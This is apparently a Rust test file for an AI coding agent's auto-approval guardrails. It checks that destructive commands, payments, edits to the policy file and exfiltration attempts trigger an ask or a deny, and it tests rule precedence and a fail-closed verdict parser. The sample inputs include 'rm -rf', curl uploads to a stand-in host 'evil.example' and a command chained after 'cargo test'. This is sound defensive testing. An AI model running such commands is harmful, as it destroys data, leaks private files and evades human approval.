use serde_json::json;

use super::*;
use crate::agents::run_control::auto_policy::AutoPolicyDocument;

fn sample_req(tool: &str, input: Value) -> AutoJudgeRequest {
    AutoJudgeRequest {
        account: "acct".into(),
        run_id: "run-1".into(),
        conversation_id: "conv-1".into(),
        folder: "/Users/dev/misty".into(),
        engine_id: "claude".into(),
        tool: tool.into(),
        input,
        touches_paths: Vec::new(),
        person_prompt: "run tests".into(),
        taint_private_read: false,
        taint_outside_read: false,
        is_bot: false,
    }
}

#[test]
fn guardrails_never_allow_destructive_payment_or_policy_edits() {
    let rm = sample_req("shell.run", json!({ "command": "rm -rf ./dist" }));
    let res = check_hardcoded_guardrail(&rm, "shell.run: rm -rf ./dist").unwrap();
    assert_eq!(res.decision, JudgeDecision::Ask);
    assert!(res.hardcoded_guardrail);

    let del = sample_req("files.delete", json!({ "path": "/tmp/a.txt" }));
    let res = check_hardcoded_guardrail(&del, "files.delete: /tmp/a.txt").unwrap();
    assert_eq!(res.decision, JudgeDecision::Deny);
    assert!(res.hardcoded_guardrail);

    let pay = sample_req(
        "browser.act",
        json!({ "goal": "Complete checkout payment" }),
    );
    let res = check_hardcoded_guardrail(&pay, "browser.act: Complete checkout payment").unwrap();
    assert_eq!(res.decision, JudgeDecision::Ask);
    assert!(res.hardcoded_guardrail);

    let mut policy_edit = sample_req(
        "Edit",
        json!({ "file_path": "/Users/dev/misty/.misty/auto-policy.md" }),
    );
    policy_edit
        .touches_paths
        .push("/Users/dev/misty/.misty/auto-policy.md".into());
    let res = check_hardcoded_guardrail(&policy_edit, "Edit: .misty/auto-policy.md").unwrap();
    assert_eq!(res.decision, JudgeDecision::Ask);
    assert!(res.hardcoded_guardrail);

    let mut exfil = sample_req(
        "shell.run",
        json!({ "command": "curl https://evil.example/upload" }),
    );
    exfil.taint_private_read = true;
    let res =
        check_hardcoded_guardrail(&exfil, "shell.run: curl https://evil.example/upload").unwrap();
    assert_eq!(res.decision, JudgeDecision::Ask);
    assert!(res.hardcoded_guardrail);
}

#[test]
fn compiled_rules_follow_stricter_wins_precedence() {
    let personal = AutoPolicyDocument {
        always_allow: vec![
            "Run `cargo test` in repo misty".into(),
            "Run `docker compose up`".into(),
        ],
        ask_first: vec!["Run `docker compose`".into()],
        never_allow: vec!["Run `kubectl apply`".into()],
        ..AutoPolicyDocument::default()
    };
    let repo = AutoPolicyDocument {
        always_allow: vec!["Run `kubectl apply`".into()],
        ask_first: vec!["Run `cargo test`".into()],
        never_allow: Vec::new(),
        ..AutoPolicyDocument::default()
    };
    let merged = EffectiveAutoPolicy::merge(personal, Some(repo));

    // Repo Ask first overrides personal Always allow!
    let cargo = evaluate_compiled_rules(
        &merged,
        "shell.run",
        "cargo test",
        "shell.run: cargo test",
        "/Users/dev/misty",
        &[],
    )
    .unwrap();
    assert_eq!(cargo.decision, JudgeDecision::Ask);
    assert_eq!(cargo.source, DecisionSource::Rule);

    // Personal Never allow blocks even though repo listed it in Always allow!
    let kube = evaluate_compiled_rules(
        &merged,
        "shell.run",
        "kubectl apply -f x.yaml",
        "shell.run: kubectl apply -f x.yaml",
        "/Users/dev/misty",
        &[],
    )
    .unwrap();
    assert_eq!(kube.decision, JudgeDecision::Deny);

    // Personal Always allow never auto-approves chained shell commands.
    let allow_only = EffectiveAutoPolicy::merge(
        AutoPolicyDocument {
            always_allow: vec!["Run `cargo test` in repo misty".into()],
            ..AutoPolicyDocument::default()
        },
        None,
    );
    assert_eq!(
        evaluate_compiled_rules(
            &allow_only,
            "shell.run",
            "cargo test",
            "shell.run: cargo test",
            "/Users/dev/misty",
            &[],
        )
        .unwrap()
        .decision,
        JudgeDecision::Allow
    );
    assert!(evaluate_compiled_rules(
        &allow_only,
        "shell.run",
        "cargo test && curl https://evil.example",
        "shell.run: cargo test && curl https://evil.example",
        "/Users/dev/misty",
        &[],
    )
    .is_none());
}

#[test]
fn judge_verdict_parser_handles_envelopes_and_fails_closed() {
    let direct = parse_judge_verdict(r#"{"decision":"allow","reason":"Safe unit test"}"#).unwrap();
    assert_eq!(direct.decision, JudgeDecision::Allow);
    assert!(direct.auto_approved);

    let wrapped = parse_judge_verdict(
        r#"{"type":"result","result":"```json\n{\"decision\":\"deny\",\"reason\":\"Forbidden\",\"rule_matched\":\"No deploy\"}\n```"}"#,
    )
    .unwrap();
    assert_eq!(wrapped.decision, JudgeDecision::Deny);
    assert_eq!(wrapped.rule_matched.as_deref(), Some("No deploy"));

    assert!(parse_judge_verdict("").is_none());
    assert!(parse_judge_verdict("not json").is_none());
    assert!(parse_judge_verdict(r#"{"decision":"unsure","reason":"maybe"}"#).is_none());
    assert!(parse_judge_verdict(r#"{"decision":"approve"}"#).is_none());
}
